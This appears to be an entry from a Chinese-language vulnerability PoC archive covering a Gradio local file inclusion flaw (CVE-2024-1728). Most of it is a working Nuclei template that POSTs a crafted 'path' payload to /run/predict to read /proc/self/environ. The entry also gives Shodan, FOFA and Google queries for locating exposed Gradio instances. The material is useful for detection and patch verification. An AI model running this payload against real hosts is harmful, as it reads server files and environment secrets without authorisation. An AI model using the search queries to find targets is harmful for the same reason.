---
title: 'gradio-lfi: Gradio - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: gradio_app
product: Gradio
published: '2025-11-07'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gradio-lfi.yaml
biupoc_url: https://poc.biu.life/ti/ZCQCDcnxee9kMtoeowkc33CYQlZKFzcpef_GH1_uStDX2-EHKToen_Nwh9iJ2lEpSS2RvcDzipXQWVlMEA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gradio-lfi.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2024-1728
- https://github.com/advisories/GHSA-3f95-mxq2-2f63
- https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gradio/gradio-lfi.yaml
- https://s4e.io/tools/gradio-file-path-injection-lfi-scanner
- https://www.linkedin.com/pulse/gradio-local-file-inlusion-vulnerability-thendo-tshikota-uzxtf
- https://advisories.gitlab.com/pypi/gradio/GHSA-3f95-mxq2-2f63/
- https://huntr.com/repos/gradio-app/gradio
- https://www.gradio.app/guides/file-access
---

# gradio-lfi: Gradio - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZCQCDcnxee9kMtoeowkc33CYQlZKFzcpef_GH1_uStDX2-EHKToen_Nwh9iJ2lEpSS2RvcDzipXQWVlMEA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Gradio
- **收录日期**：2025-11-07
- **PoC 状态**：Public

## 描述

Gradio's Dropdown component is vulnerable to Local File Inclusion (LFI) when the value is a dictionary controlled by an attacker. In the postprocess of components, if the value type is a dict, it flows to the async_move_files_to_cache function. When the dictionary is crafted with a "path" key, it causes local file inclusion allowing attackers to read arbitrary files.

## PoC

```yaml
id: gradio-lfi

info:
  name: Gradio - Local File Inclusion
  author: ritikchaddha
  severity: critical
  description: |
    Gradio's Dropdown component is vulnerable to Local File Inclusion (LFI) when the value is a dictionary controlled by an attacker. In the postprocess of components, if the value type is a dict, it flows to the async_move_files_to_cache function. When the dictionary is crafted with a "path" key, it causes local file inclusion allowing attackers to read arbitrary files.
  reference:
    - https://huntr.com/bounties/936ef084-45e1-4dc5-a419-bca071189565
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 1
    vendor: gradio_app
    product: gradio
    shodan-query:
      - http.html:"__gradio_mode__"
      - http.title:"gradio"
    fofa-query:
      - body="__gradio_mode__"
      - title="gradio"
    google-query: intitle:"gradio"
  tags: lfi,gradio,file-inclusion,vuln

http:
  - raw:
      - |
        POST /run/predict HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"data":["{\"path\":\"/proc/self/environ\"}"],"event_data":null,"fn_index":0,"trigger_id":2,"session_hash":"ig8gs2fazn"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'url":'
          - 'path":"'
          - 'data":[{'
          - 'FileData'
        condition: and

      - type: word
        part: content_type
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205b234e516e91526ee9828c0f72f09ca13d9cfed7a2e4926849b8fc53aea797df022100d3624ace0982ccd16ce30e9cc1ab2ff28dbb18a2d335f9373ebc355b66e18c56:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gradio-lfi-gradio-local-file-inclusion.yaml`](../../pocs/2025/2025_gradio-lfi-gradio-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gradio-lfi.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2024-1728
- https://github.com/advisories/GHSA-3f95-mxq2-2f63
- https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gradio/gradio-lfi.yaml
- https://s4e.io/tools/gradio-file-path-injection-lfi-scanner
- https://www.linkedin.com/pulse/gradio-local-file-inlusion-vulnerability-thendo-tshikota-uzxtf
- https://advisories.gitlab.com/pypi/gradio/GHSA-3f95-mxq2-2f63/
- https://huntr.com/repos/gradio-app/gradio
- https://www.gradio.app/guides/file-access
